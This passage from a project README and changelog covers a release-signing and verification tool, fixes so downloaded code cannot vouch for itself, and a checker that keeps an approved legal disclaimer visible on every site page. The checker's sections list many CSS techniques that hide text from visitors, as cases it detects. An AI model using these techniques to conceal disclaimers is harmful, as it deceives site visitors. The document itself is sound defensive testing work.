    # once, in prototype/: python3 -m venv .venv && .venv/bin/pip install --require-hashes -r requirements.lock && . .venv/bin/activate
    python -m app.release keygen --out ~/bnh-private/release-signer.key --name alice   # each signer, once
    python -m app.release make --root . --version 0.5.49 --out ../release/release.json  # from a clean checkout
    python -m app.release sign ../release/release.json --key ~/bnh-private/release-signer.key --name alice
    python -m app.release verify ../release/release.json --signers ../release-signers.json --root . [--not-older-than 0.5.48] [--json]

- `make` lists every file **git tracks** under `--root` with its sha256 and size
  (`bnh-release/1`, sorted, with the source commit) and writes a plain `SHA256SUMS` next to
  it (`sha256sum -c` works without this tool). Untracked files such as `.env`, keys and
  databases are never swept in. Refuses uncommitted changes to tracked files, symlinks, and
  overwriting an existing release. Since 0.5.166 (`release-git-v1`) every file is compared
  with the commit byte for byte instead of trusting `git status`, and only a safe `git` runs
  (section below). Since 0.5.169 (`release-git-env-v1`) git ignores replacement objects
  (`git replace`) and gets only PATH, `LC_ALL=C` and `GIT_NO_REPLACE_OBJECTS=1` from your
  shell; `make` refuses to start with `LD_PRELOAD`/`LD_AUDIT` set. Since 0.5.134 (`release-files-v1`) it checks every name
  first (a link to nothing included) and writes both files whole or neither (section below).
- `sign` adds one signature to `release.sigs.json` (`bnh-release-signatures/1`) over the
  release's sha256 with its own `purpose`, so a job or report signature can't stand in for
  it. Never creates a key; refuses a key file others can read, a second signature from the
  same name or key, and a signature file that belongs to another release. Since 0.5.128
  (`release-lock-v1`) it makes the signature first, then reads, checks and writes the
  signature file under a lock (`release.sigs.json.lock`, git-ignored), so two signers at
  once on one machine can't drop each other's signature (section below).
- `keygen` writes an owner-only key, never overwrites one and refuses any folder inside a
  git checkout. It prints the public half as the JSON line to add to the signer list.
- The signer list (`bnh-release-signers/1`: `threshold` and `signers` with `name` and
  `public_key`) is pinned on each rig; a release can't bring its own. Threshold must be at
  least 2 and no more than the signers listed; the same key can't be listed twice.
- `verify` passes only when the manifest is well formed, enough distinct pinned signers
  signed exactly it, **every** signature present from a listed signer is valid (a listed
  name with a different key fails), and with `--root` every listed file matches, nothing is
  a symlink or points outside, and nothing else in the folder could be imported by Python
  (`release-folder-v1`, 0.5.57: no extra `.py`, `.pyc`, `.so`, `.pth` or other importable
  file, no links, no folder it can't read, and every `__pycache__` file this Python might
  load is byte-for-byte what it builds from the checked source; other extra files are
  notes; `data/`, `venv`, `node_modules` and hidden folders are skipped).
  Signatures from people not on the list are noted and not counted. `--not-older-than`
  refuses an old signed release (rollback). Since 0.5.134 it also fails when the
  `SHA256SUMS` next to the manifest (or `--sums`) isn't exactly the signed list (a missing
  one is a note). Exit 0 ok, 1 not ok, 2 unusable input.

**Limits:** it proves enough named people agreed to ship exactly these files, not that the
code is safe or that a signer's computer was clean. It checks Python files the worker runs,
not llama.cpp, model files (those have `model_registry` pins) or the OS. No real signer keys
exist yet and no release has been signed: choosing the signers is an owner step.

## A download can't vouch for itself (0.5.235, `signers-place-v1`)

Code audit, hundred-and-thirty-second pass: **the Stay Safe page's download check.** Until
0.5.234 the page said to run `app.release verify release.json --signers signers.json --root .`
inside the download. Two holes, both shown in `tests/test_signers_place.py`:

1. That runs the **download's own checker**. A two-line fake `app/release.py` that prints
   "OK: enough different signers signed exactly these files" passed, run the page's way.
2. The page never said where `signers.json` comes from, so the one in the download was the
   obvious pick. A fake copy can list its own two keys, sign itself with them, and pass even
   the real checker.

**Now:** the repo keeps the signer list as `release-signers.json` at its **top level**, outside
`prototype/`, so `release make --root .` (run in `prototype/`) never puts it in a release.
`verify` fails when the signer list is inside `--root` or in the manifest's folder ("came with
the release ... Use release-signers.json from your own copy of the GitHub repo"), judging both
the path as given and where its links lead, and comparing folders, not text (`prototype-keys/`
is not inside `prototype/`). When the checker itself runs from inside `--root` it adds a note
(normal in your own checkout; a nudge for anyone checking a download that way). The report
gets `place_rule`. The page now says:

    python -m app.release verify <download>/release.json --signers ../release-signers.json --root <download>/prototype

run from `prototype/` in your own clone, never with a checker or signer list from the download.

**Limits:** code can't make a fake checker refuse itself; only running your own copy does that,
so the page's words carry this part. Your own clone is only as good as where you cloned it
from (the page names the one GitHub address). No signer keys exist yet and no release has been
signed. 16 tests (12 fail on 0.5.234); 14 of 14 deliberate breaks caught. Software only.

## The rig tools and the probe run on a plain `python3` (0.5.236, `bare-python-v1`)

Code audit, hundred-and-thirty-third pass: **the first commands on a GPU machine, run the way
the docs say.** /contribute gives volunteers `python3 -m app.gpu_probe_cli` straight after
`git clone`, and USER_TODO's Phase 3 steps give the owner `hw_inventory`, `gpu_sensors`,
`gpu_run` and `phase3_check` on the rig with no venv or `pip install` before them. Tried on
0.5.235 with Ubuntu 24.04's own Python 3.12 and nothing installed:

| Tool | On 0.5.235 | Why |
|---|---|---|
| `gpu_probe_cli`, `hw_inventory`, `gpu_sensors` | worked | standard library only |
| `gpu_run` | `No module named 'httpx'`, then `'dotenv'` | `card_lock` -> `secret_file` -> `worker_guard` for `say`; `settings_names` for `looks_secret` |
| `phase3_check` | `No module named 'fastapi'`, then `'httpx'` | `json_file` -> `input_limits` (the web middleware) for the bracket counter; `worker_guard` for `say` |

And on Python 3.8 to 3.10 (Ubuntu 20.04/22.04, Debian 11) `gpu_run` died with a traceback
about `datetime.UTC`.

**Now:** the bracket counter and `finite_float` live in `app/json_limits.py` (standard library
only; `input_limits` and `worker_guard` re-export them), `secret_file`, `json_file` and
`phase3_check` take `say` from `app/screen.py`, and `settings_names` imports python-dotenv only
inside `check()`, which `gpu_run` never calls. `gpu_run` answers an older Python with one line
and exit 2: `python3 -m app.gpu_run needs Python 3.11 or newer; this is Python 3.10.20.
Ubuntu 24.04's python3 is 3.12. Nothing was run.` The probe, `hw_inventory`, `gpu_sensors` and
`phase3_check` run on 3.8 and newer. USER_TODO, the roadmap and this README write the five as
`python3 -m`: Ubuntu has no `python` command outside a venv.

**Tests** (`tests/test_bare_python.py`, 28): every module each tool can import, followed through
the package, has only standard-library imports at module level (python-dotenv inside
`settings_names.check()` is the one allowed function-level exception); the probe and three rig
tools still parse as Python 3.8, and so does `gpu_run`, with its check before `datetime.UTC`;
the check itself is cut from the file and run with a pretend 3.8, 3.10, 3.11 and 3.12; `--help`
and a real run of all five under `python -S` (no site-packages, like a fresh machine), after
checking that mode really can't import httpx, FastAPI or python-dotenv; and USER_TODO writes
them as `python3`. Where other Pythons are installed (not in CI), all five run on each: done here
on 3.8, 3.9, 3.10, 3.12, 3.13 and 3.14. **17 fail on 0.5.235** (11 of the 22 CI runs). 13 of 13
deliberate breaks caught here; in CI 11, since two (a 3.11-only call, a 3.9-only string method)
only show on an older Python.

**Limits:** no GPU, so the real runs record "no cards"; `vulkaninfo` was a stand-in script on
this machine. The worker and coordinator still need the venv from the Quick start.

## The approved disclaimer on every page (0.5.238, `disclaimer-v1`)

The owner's lawyer approved one disclaimer on 2026-12-18, and the docs said it was "in every
page footer since 0.5.204". On 0.5.237, 9 of the 12 public pages had it; `/thanks`,
`/meme-thanks` and `404.html` (where people land after a form, or after a wrong address) had
no footer at all, and nothing would have noticed a page losing the words or a reworded copy.

**Now:** those three pages have the same footer as the other subpages, and
`python -m app.site_check static` (CI runs it on every site change) reads the approved words
from `docs/plan/COMPLIANCE-DRAFTS.md` (the quote under `**Disclaimer**`) and checks every
public page (`app/disclaimer_check.py`):

    FAIL  disclaimer      thanks.html: has no visible <footer>, so it doesn't carry the approved disclaimer (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v1)
    FAIL  disclaimer      casino.html: footer doesn't carry the approved disclaimer word for word (missing or reworded: "Its price can go to zero."; ...)
    PASS  disclaimer      all 12 pages carry the approved disclaimer in their footer (disclaimer-v1)

Spacing, line breaks, `&nbsp;`, character references and markup inside the words are fine, and
so are words around them ("Draft project.", "No gambling is offered on this site."). Text a
visitor can't see doesn't count: comments, `<script>`, `<style>`, `<template>`, `<noscript>`,
and anything under `hidden`, `aria-hidden="true"` or inline `display:none` /
`visibility:hidden`. Pages in folders `netlify.toml` hides (`docs/`) aren't public and aren't
checked. To change the wording, change the quote in the compliance doc first; every page then
fails until it matches. If the doc is missing from the folder being checked (a test site), it is
a note; if the doc is there without the quote, it fails, so the check can't switch itself off.

**Tested:** 46 tests in `tests/test_disclaimer.py`, 5 of them fail on 0.5.237. 12 deliberate
breaks of the checker: 11 caught; the twelfth (collecting text outside footers) changes no
result, since that text is thrown away when a footer starts. **Not checked:** CSS from a
stylesheet that hides the footer (only inline styles are read), and text colour or size.
*(The stylesheet gap is closed in 0.5.239, below.)*

## A stylesheet can't hide the approved disclaimer (0.5.239, `disclaimer-v2`)

`disclaimer-v1` only read inline `style=""` attributes. Shown on 0.5.238 with the real
`mine.html` and the real `/assets/site.css`: putting the disclaimer in the site's existing
`sr-only` class (screen readers only), or adding one rule such as `footer p:last-child{display:none}`
to `site.css`, hid the words from every sighted visitor while `site_check static` still said
"all 12 pages carry the approved disclaimer".

**Now** `app/disclaimer_check.py` reads the CSS each page really uses: every local
`<link rel="stylesheet">` (not `alternate`, `disabled` or print-only) and every `<style>` block,
including rules inside `@media`, `@supports`, `@layer` and `@container` (a phone-only rule hides
it from phone visitors; print-only rules are skipped). It matches each rule's selector against
the elements around the disclaimer (tags, classes, ids, attributes, `>`, `+`, `~`, descendants,
`:not()`, `:is()`, `:where()`, `:nth-child()` and friends) and leaves out text that a style hides:

    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: clip:rect(0 0 0 0) from `.sr-only` in /assets/site.css (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v2)

Hiding styles it knows: `display:none`, `content-visibility:hidden`, `opacity:0`, a `clip` or
`clip-path` that leaves nothing, `transform` scaled to 0 (these hide everything inside), and
`visibility:hidden`, `font-size:0`, a transparent `color`/`-webkit-text-fill-color`, a far
negative `text-indent` (inherited, so a closer element can set them back; `2em` of nothing is
still nothing). It leans to "hidden", so CI never misses one: a hiding rule counts even if a later
rule shows the element again, a selector part it can't evaluate (`:has()`, `:lang()`) counts as
matching and the failure says so, and a stylesheet it can't read (another site, a missing file,
`@import`, nested rules) fails a page that otherwise has the words. **Not checked:** text moved
off-screen with `position`/`margin`, text the same colour as the background (`a11y_check` checks
contrast), sizes from `calc()`, and anything a script changes after loading. *(Off-screen and
squeezed boxes are checked since 0.5.240, below.)*

**Tested:** 119 tests in `tests/test_disclaimer_styles.py` (the real 12 pages with the real
stylesheet pass; the `sr-only` and added-rule cases above fail on the real files). 14 deliberate
breaks of the checker, 14 caught. Still standard library only (`python -S -m app.site_check static`).

## Moved off-screen or squeezed into 1px doesn't count either (0.5.240, `disclaimer-v3`)

Code audit, hundred-and-thirty-sixth pass, the gap 0.5.239 wrote down. `site.css` already has
two classes that move an element out of sight: `.hide{position:absolute;left:-9999px}` (the
forms' honeypot field) and `.skip{position:absolute;left:-999px}` (the skip link before it gets
focus). Shown on 0.5.239 with the real `mine.html` and the real stylesheet: putting the
disclaimer paragraph in either class, or giving it `margin-left:-9999px`,
`transform:translateX(-9999px)`, `width:1px;height:1px;overflow:hidden` or the standalone
`scale:0`, still passed `site_check static`. Measured in Chromium at 390px and 1440px, all six
left 0 (or 1) visible pixels of the paragraph.

**Now** an element and everything in it is also hidden when it is positioned (`absolute`,
`fixed`, `relative`) and `left`/`right` move it far either way, `top` far up or `bottom` far
(the `inset` names too); when `margin-left`/`margin-inline-start` move it far, or
`margin-top`/`margin-block-start` far up (shorthands too); when `translate...()` or the
`translate` property move it far on any axis, or `scale` is 0; or when a size is 1px or less and
`overflow` or `contain: paint|strict|content` clips it. "Far" is at least 500px, 30em, or 100%
/ 100vw / 100vh. The message names both rules of a pair:

    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: left:-9999px from `.hide` in /assets/site.css, with position:absolute from `.hide` in /assets/site.css (moved off-screen) (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v3)

Still passing, on purpose: an offset with no `position` (it does nothing), `sticky`, the usual
centring trick (`left:50%; transform:translateX(-50%)`), `top:100%` or `top:9999px` (further
down the page is still reachable by scrolling; Chromium agrees), a 2px clipped box, and a
`height:0` box without clipping (its text spills out and shows). **Not checked:** offsets
from `calc()`, `min()` or a variable, an ancestor that clips a box moved only a little, text
the same colour as its background, and anything a script does.

**Tested:** 88 tests in `tests/test_disclaimer_offscreen.py`; **56 fail on 0.5.239**, the 32
that pass are the cases that must stay visible and the real pages. 16 deliberate breaks of the
fix (relative not counted, sticky counted, offsets without position, `top:9999px` counted,
`right` ignored, 50% counted as far, a 2px box counted, a tiny box without clipping counted,
`contain`/`translate`/`scale` ignored, stylesheet box rules not read, and more): **16 of 16
caught**. Still standard library only; `python3.11 -S -m app.site_check static` passes.

## Variables, sums and negative opacity don't get past it (0.5.241, `disclaimer-v4`)

Code audit, hundred-and-thirty-seventh pass, the first gap 0.5.240 wrote down. `disclaimer-v3`
only understood plain values, so all of these hid the disclaimer while `site_check static` still
passed: `:root{--quiet:none}` then `display:var(--quiet)`; `display:var(--nope, none)` (a
fallback); a variable that points at another one; `left:calc(50% - 99999px)` or
`left:min(-9999px, 0px)` on a positioned paragraph; `opacity:calc(1 - 1)`; `opacity:-1` (the
browser treats anything below 0 as 0); and `font-size:calc(0px)`. Measured in Chromium on the
real `mine.html` with the real `site.css`, at 390 and 1440 px wide: each left 0 visible pixels,
an opacity of 0 or a 0px font. The plain page, `left:calc(50% - 10px)`, a variable set nowhere,
and `top:clamp(0px, 9999px, 99999px)` stayed visible.

**Now:**
* `var()` is filled in from the custom properties (`--name`) set on the element or its
  ancestors, nearest first (like the browser), with the fallback when none is set or it is set
  to `initial`, and variables inside variables (a loop makes the browser drop the line, so it
  hides nothing). Every value a variable could take counts, because the check doesn't run the
  cascade. A variable set nowhere with no fallback makes the browser drop the line, so it hides
  nothing. More than 256 combinations counts as hidden, with a message saying so.
* `calc()`, `min()`, `max()` and `clamp()` are worked out, also inside `translate()`,
  `scale()` and `inset()`. With one unit the answer keeps it (`calc(-9999px)` is `-9999px`);
  with mixed units it is worked out at 390 and 1440 px wide (`%` as the page width, `em` as
  16px), and "far" is a whole page width, so `calc(50% - 10px)` still passes.
* `opacity` at or below 0 hides.

The message names the variable and where it was set:

    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: display:none from `footer p:last-child` in /assets/site.css (written display:var(--quiet), with --quiet:none from `:root` in /assets/site.css) (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v4)

**Not checked:** text the same colour as its background (`a11y_check` checks contrast),
`@property` starting values, the `all` shorthand, `clip: rect()` with `calc()`, other math
functions (`round()`, `abs()`, `sin()`), an ancestor that clips a box moved only a little, and
anything a script does.

**Tested:** 95 tests in `tests/test_disclaimer_vars.py`, including the real site's own
variables (the 12 real pages still pass with `var(--muted)` and friends) and the measured cases
on the real page; **62 fail on 0.5.240**, the 33 that pass are the cases that must stay visible.
21 deliberate breaks of the fix (custom properties dropped, fallback ignored, only the element's
own settings read, a setting from an unreadable selector ending the search, `initial` ignored,
nested variables or every candidate after the first ignored, too many combinations passing,
mixed units skipped or measured in px, one page size only, `min`/`max` swapped, `clamp` wrong,
negative opacity allowed, brackets inside `translateX()`, `/` or `-` worked out wrong, and
more): **21 of 21 caught**. Still standard library only.

## Faint, filtered or recoloured text doesn't get past it (0.5.242, `disclaimer-v5`)

Code audit, hundred-and-thirty-eighth pass, the first gap 0.5.241 wrote down ("text the same
colour as its background"). `a11y_check` already fails plain low-contrast colours, so that was
tried first; it catches `color:#090705` on the page's `#090705`. But these passed **both**
`site_check static` and `a11y_check`: `filter:brightness(0)`, `filter:opacity(0)`,
`filter:blur(8px)`, `-webkit-text-fill-color:#090705` (every browser paints text with it instead
of `color`; set on `footer` it reaches every line), `color:#090705;-webkit-text-fill-color:currentcolor`,
`opacity:.1`, and `color:color-mix(in srgb,#090705 100%,white)`. Measured in Chromium on the real
`mine.html` and `site.css`, at 390 and 1440 px: 0 pixels of the disclaimer stood out from the
page in each case (`brightness(.3)` left a few faint ones). Still readable there:
`filter:opacity(-1)` (invalid, so dropped), `contrast(0)`, `body{filter:contrast(0)}`, `blur(1px)`
and `mix-blend-mode:multiply` (the footer is its own layer).

**Now:** the check works out what colour the words are painted in and what is behind them, and
fails below **4.5:1** contrast (WCAG AA for 12px text, the bar `a11y_check` uses everywhere):
* text colour: `-webkit-text-fill-color` when set, otherwise `color`, with `currentcolor`,
  `initial` and inheritance followed, read by the new `app/css_color.py` (named colours, hex,
  `rgb()`, `hsl()`, `hwb()`, `color-mix()` in srgb; standard library only);
* then every `filter` colour function (`brightness`, `contrast`, `grayscale`, `hue-rotate`,
  `invert`, `opacity`, `saturate`, `sepia`, using the Filter Effects spec's matrices) and every
  `opacity` on the paragraph and the elements around it;
* against the nearest background colour (a see-through one laid over the next one up, every
  gradient stop counted, the filter of the element that paints it applied to it as well; the
  page's own `html`/`body` background stays unfiltered, as in Chromium);
* `filter:opacity(0)`, a blur of 2px or more, or `filter:url(...)` hides the element outright.

Its colours match Chromium's pixels: `invert(1)` gives `#555d64` (Chromium `#555d64`),
`brightness(.3)` `#33312e` (`#33312f`), `opacity:.1` `#191614` (`#191714`).

    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: too faint to read: text #000000 on #090705 is 1.04:1, needs 4.5:1 (color:#aaa29b from `footer` in /assets/site.css (written color:var(--muted), with --muted:#aaa29b from `:root` in /assets/site.css); on background:#090705 from `body` in /assets/site.css (written background:var(--bg), with --bg:#090705 from `:root` in /assets/site.css); filter:brightness(0) from `footer p:last-child` in /assets/site.css) (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v5)

**Leans to "hidden" (fails with a message):** a colour it can't read (`oklch()`, `lab()`,
`light-dark()`, `color-mix()` in another space or with shares over 100%), a background image, and
readable-but-weak text such as `filter:invert(1)` on the footer grey (3:1). An `opacity` is
counted against the text only, so faded text on a contrasting box of its own can fail. The
failure now names what hid the disclaimer itself, not another line of the footer.

**Not checked:** tiny text (`font-size:1px` shows one pixel in Chromium and still passes),
`mix-blend-mode`, `text-shadow`/`-webkit-text-stroke`, something drawn over the words, and the
older list (`@property`, `all`, other math functions, scripts).

**Tested:** 128 tests in `tests/test_disclaimer_colors.py`, including every measured case on the
real page and all 12 real pages passing; **55 fail on 0.5.241** (the 73 that pass are must-stay-
visible cases and the colour maths). Five older tests now put their light text on the site's
dark page (on the default white page it really is too faint, which the new check rightly
catches), and the allowed-imports test lists `app` (for `app.css_color`). 22 deliberate breaks
(fill colour ignored, filters or opacity skipped, the bar at 3:1, negative filter amounts
accepted, gradient stops ignored, `body`'s filter applied to the page, filters never applied to
the background, the blur limit at 10px, `url()` trusted, unreadable colours or background images
passing, see-through backgrounds taken as solid, wrong brightness/invert/`color-mix()`/luminance
maths, the combination cap ignored, the message naming the wrong line, and more): **22 of 22
caught**.

## Tiny text doesn't get past it (0.5.243, `disclaimer-v6`)

Code audit, hundred-and-thirty-ninth pass, the gap 0.5.242 wrote down ("tiny text"). On 0.5.242
only a font size of exactly 0 was caught, and the `font` shorthand wasn't read at all, so even
`font:0/0 a` (a zero size written the short way) passed. Measured in Chromium on the real
`mine.html` and `site.css` at 390 and 1440 px (the height of the disclaimer's text lines): 21
ways left lines 0 to 3.75px high while `site_check static` stayed green, among them
`font-size:1px`, `font-size:.05em`, `font:1px a`, `transform:scale(.05)`, `scale:.05`,
`zoom:.05`, `font-size-adjust:.01`, `font-size:.3vw` (1px on a phone), `html{font-size:1px}`
with `1rem`, and `footer{zoom:.5}` with `scale:.5`. The plain page has 15px lines (12px text).

**Now:** the check works out how big the words come out on screen and fails under **9px**
(`MIN_TEXT_PX`, the smallest size browsers name, `xx-small`; the site's smallest text is 10px,
the disclaimer 12px), on both screen widths:
* font size from the root down: the `font` shorthand's size, absolute units, `em`/`%`/`ex`/`ch`
  from the parent, `rem` from the root, `vw`/`vh`/container units at 390 and 1440 px, the size
  keywords (`smaller` divides by 1.2), `calc()`/`min()`/`max()`/`clamp()`, and the browser's own
  `font-size:smaller` on `<small>`, `<sub>` and `<sup>` (five nested `<small>`s add up to 4.8px;
  a page rule that surely applies replaces the browser's own);
* times every `transform` scale (`scale*()`, `matrix()`, `matrix3d()`, the smaller axis), `scale`
  and `zoom` on the paragraph and above it, and `font-size-adjust`.

    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: too small to read: the text comes out about 3.6px on a 390px-wide screen, needs 9px (font-size:1.2em from `footer p:last-child` in /assets/site.css; font-size:12px from `footer` in /assets/site.css; scale:.5 from `footer p:last-child` in /assets/site.css; zoom:.5 from `footer` in /assets/site.css) (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v6)

Matches Chromium where it matters: `zoom:0` counts as 1 and a negative `font-size` is dropped,
both measured. **That fixed a false alarm v1 to v5 had:** `font-size:-5px` failed CI although
Chromium ignores it and shows 12px text. A size or scale it can't work out (`round()`, `abs()`)
counts as too small; every value any matching rule could give counts.

**Not checked:** letters piled on top of each other (`letter-spacing:-1em`), `perspective` with
`translateZ()`, `mix-blend-mode`, `text-shadow`/`-webkit-text-stroke`, something drawn over the
words, the visitor's own minimum font size setting, and the older list.

**Tested:** 126 tests in `tests/test_disclaimer_size.py` (every measured case on the real page,
all 12 real pages, the size, shorthand, scale and `font-size-adjust` maths). All 21 measured
hiding cases pass on 0.5.242, and its `font-size:-5px` false alarm fails the must-pass list.
22 deliberate breaks of the fix (floor at 5px, the shorthand ignored, a weight read as a size,
`smaller` not divided, `em` from the root, ancestors' scales or `zoom` ignored, `zoom:0` counted,
the larger axis taken, `font-size-adjust` or `<small>` ignored, a page rule never replacing the
browser's own, unknown sizes passing, `rem` from the parent, only one screen width, and more):
**22 of 22 caught** (one, the default size when a rule may not apply, only after a test was
added for it).

## Piled-up or pulled-apart letters don't get past it (0.5.244, `disclaimer-v7`)

Code audit, hundred-and-fortieth pass, the gap 0.5.243 wrote down. v6 checked the size of the
letters but not the space between them. Measured in Chromium on the real `mine.html` and
`site.css` at 390 and 1440 px (each character's box, and a picture of the paragraph), all
passing `site_check static` on 0.5.243:
* `letter-spacing:-1em`: every letter in one spot, the line pushed 1,826px off the left edge;
* `-.2em`, `-.3em`, `-20%`, `-1vw` (-3.9px on a phone), `calc(1em - 30px)`: letters run into
  each other (33-100% of neighbours overlapping);
* `footer{font-size:24px;letter-spacing:-.1em}` with the text back at 12px: the browser turns
  `-.1em` into -2.4px on the footer and the text inherits the px, so it is -0.2em of 12px;
* `letter-spacing:2em`: a column of loose letters; `3em`: words run past a phone's right edge;
* `word-spacing:-.2em`: the words run together ("workonthisnetwork").

**Now:** `letter-spacing` must come out between **-0.1em and 1em** of the text's own size
(`MIN_SPACING_EM`, `MAX_LETTER_SPACING_EM`) and `word-spacing` at least -0.1em, on both screens.
Worked out like the browser: `em`/`ex`/`ch` from the element that sets it (from the largest size
that element may have), `%` from the text itself (Chromium keeps it as a share), `rem` from the
root, `vw` per screen, `calc()` and friends, `var()`, inherited from the nearest element that sets
it, an invalid value (`letter-spacing:5`) dropped so the one above applies. An amount it can't
work out (`round()`) counts as hidden.

    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: letters pile on top of each other: letter-spacing comes out -1em of the 12px text, needs at least -0.1em on a 390px-wide screen (letter-spacing:-1em from `footer p:last-child` in /assets/site.css) (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v7)

Still passing, measured readable: `-.1em` (tight but clear), `-10%`, `1em`, `normal`,
`word-spacing:50em` (one word a line), and the site's own tracking (-.065em to .22em).

**Not checked:** `perspective` with `translateZ()`, `font-stretch`/`font-variation-settings`
squeezing letters, `text-align:justify` stretching words, `mix-blend-mode`,
`text-shadow`/`-webkit-text-stroke`, something drawn over the words, the visitor's own minimum
font size setting, and the older list.

**Tested:** 53 tests in `tests/test_disclaimer_spacing.py` (every measured case on the real page,
the readable ones, all 12 real pages, the px maths). 13 deliberate breaks of the fix (floor at
-0.3em, ceiling at 3em, `em` from the text, `%` from the parent, the smallest parent size,
`word-spacing` ignored, an invalid value read as 0, one screen only, unknown amounts passing,
the check never called, the properties never read, `rem` from the parent, a bare number read as
px): **13 of 13 caught**.

## 3D tricks don't get past it (0.5.245, `disclaimer-v8`)

Code audit, hundred-and-forty-first pass, the gap 0.5.244 wrote down. v6 read only the scale
functions of a `transform`; the third dimension went unread. Measured in Chromium on the real
`mine.html` and `site.css` at 390 and 1440 px (line heights from a Range, and the pixels of a
footer picture that stand out from its background: about 7,000 on the plain page, about 390 on
an empty footer), passing `site_check static` on 0.5.244:
* `rotateX(90deg)`, `rotate:x 90deg`, `rotate3d(1,0,0,90deg)`: edge-on, 0px lines, nothing drawn;
* `rotateX(80deg)`: 2.6px lines; `rotateY(89deg)`: a box 6px wide; `perspective:400px` on the
  parent with `rotateX(85deg)`: 2.2-2.7px lines;
* `perspective(100px) translateZ(150px)`: past the viewer's eye, nothing drawn;
* `rotateY(180deg)` with `backface-visibility:hidden`: nothing drawn;
* `skewX(80deg)`: every line a streak; `skewX(60deg)`: barely readable.
And three more that failed only by accident: `perspective(100px) translateZ(-900px)` (or the
parent's `perspective:100px` with `translateZ(-900px)` / `translate:0 0 -900px`) left 1.5px lines,
but v1-v7 failed them as "moved off-screen", the same rule that wrongly failed
`translateZ(-900px)` with **no** perspective, which Chromium draws unchanged.

**Now:** every transform function, the `translate`/`rotate`/`scale` properties and the parent's
`perspective` are multiplied into one 4x4 matrix in the browser's order, for every combination
the styles allow. The matrix is drawn flat like the browser does (divided by depth) at the
element's centre; the text shrinks by the smaller axis times the sine of the angle left between
the axes, and the 9px floor applies. A centre at or behind the viewer's eye, or
`backface-visibility:hidden` with the back turned (Chromium's test: `rotateY(180deg)` yes,
`scaleX(-1)` no), hides it. Two scales on one element now multiply (v6 took the smaller). The
depth of a translation no longer counts as off-screen.

    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: too small to read: the text comes out about 1.2px on a 390px-wide screen, needs 9px (font-size:12px from `footer` in /assets/site.css; transform:perspective(100px) translatez(-900px) from `footer p:last-child` in /assets/site.css) (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v8)
    FAIL  disclaimer      mine.html: footer has the approved disclaimer, but a visitor can't see it: transform:rotatey(180deg) from `footer p:last-child` in /assets/site.css turns its back to the viewer, and backface-visibility:hidden from `footer p:last-child` in /assets/site.css hides a turned-away back (docs/plan/COMPLIANCE-DRAFTS.md, disclaimer-v8)

Matches Chromium where measured: `rotateX(30deg)` 0.87 (13px lines of 15), `perspective:1000px`
with `translateZ(-100px)` 0.91 (13.6px), `perspective:100px` with `translateZ(50px)` 2x (30px).
Still passing, measured readable: `translateZ(-900px)` with no perspective, a `perspective`
alone, `rotateY(180deg)` (mirrored), `rotate(10deg)`, `rotate(180deg)`, `skewX(20deg)`,
`skewX(35deg)`, `rotateX(30deg)`, `backface-visibility:hidden` alone or with `scaleX(-1)`.
Leans to "hidden": a skew past about 41 degrees fails the 12px disclaimer (`skewX(45deg)` reads,
but runs off a phone's left edge); a depth in `vw` or `%` counts as can't-work-out.

**Not checked:** `transform-style:preserve-3d` chains (counted as flat steps), `transform-origin`
and `perspective-origin` (read at the centre), text made bigger than the screen,
`font-stretch`/`font-variation-settings`, `text-align:justify`, `mix-blend-mode`,
`text-shadow`/`-webkit-text-stroke`, something drawn over the words, the visitor's own minimum
font size setting, and the older list.

**Tested:** 92 tests in `tests/test_disclaimer_3d.py` (every measured case on the real page, the
readable ones, all 12 real pages, the matrix maths, which way a matrix faces). On 0.5.244 **10 of
the 13 measured hiding cases passed CI**, and the readable `translateZ(-900px)` cases failed. 16
deliberate breaks of the fix (no sine, no depth divide, "behind" never, backface ignored or tested
by the determinant, the parent's perspective or the `rotate` property ignored, matrices multiplied
the wrong way round, the wrong `rotateX` axis, `tan()` of degrees, `matrix3d()` read row by row,
depth still off-screen, unknown transforms passing, two scales taking the smaller, no 1px
perspective floor, a lone perspective counted): **15 of 16 caught**; the 16th changes nothing,
because a perspective with no transform after it leaves the matrix unchanged anyway (that check
only skips work).


Code audit, hundred-and-thirty-fourth pass: **every other tool, run the same way.** Last pass
made five tools run on a bare `python3`. Running all 35 `python -m app.<tool>` commands and
`demo_worker.py` the way a fresh clone does (`python -S`, no installed packages) on 0.5.236:
16 worked, **19 stopped with a Python traceback** ending in `ModuleNotFoundError: No module
named 'packaging'` (or `'dotenv'`, `'httpx'`, `'httpcore'`, `'cryptography'`, `'yaml'`), and so
did the worker. Two of them are run by people with no venv on purpose: `release verify`, which
the Stay Safe page asks anyone checking a download to run from their own clone, and `release
keygen`, which USER_TODO asks the second release signer to run on their own computer. Neither
page had an install step, and a traceback is exactly what a broken or fake download looks like.

**Now:** `app/__init__.py` installs a small `sys.excepthook` (`app/missing_packages.py`,
standard library only, parses as Python 3.8). When a `ModuleNotFoundError` reaches the top of
one of this project's programs and the missing module comes from a package in
`requirements.lock`, it prints instead:

    python -m app.release can't run here: the package packaging isn't installed for this Python (/usr/bin/python3.12).
    Install the project's pinned packages once, from the prototype folder (each file is checked against its sha256 in requirements.lock):
        python3 -m venv .venv
        .venv/bin/pip install --require-hashes -r requirements.lock
    then run it with .venv/bin/python instead of python3 (or run '. .venv/bin/activate' first).
    Nothing was run: it stopped while loading its code.
    [missing-packages-v1]

Inside a venv it names that venv's own `pip`; under `-S` it says `-S` hides installed packages.
The last line says whether the tool had started: "Nothing was run" only when every frame of
this project's code was still a module body; otherwise "It stopped partway, the first time it
needed X; what it printed above is all it did" (`ledger_format --help` is the one that gets
this today). Exit code stays Python's 1. Everything else keeps the normal traceback: other
errors, a missing standard-library module (a Python built without `_sqlite3`), a missing
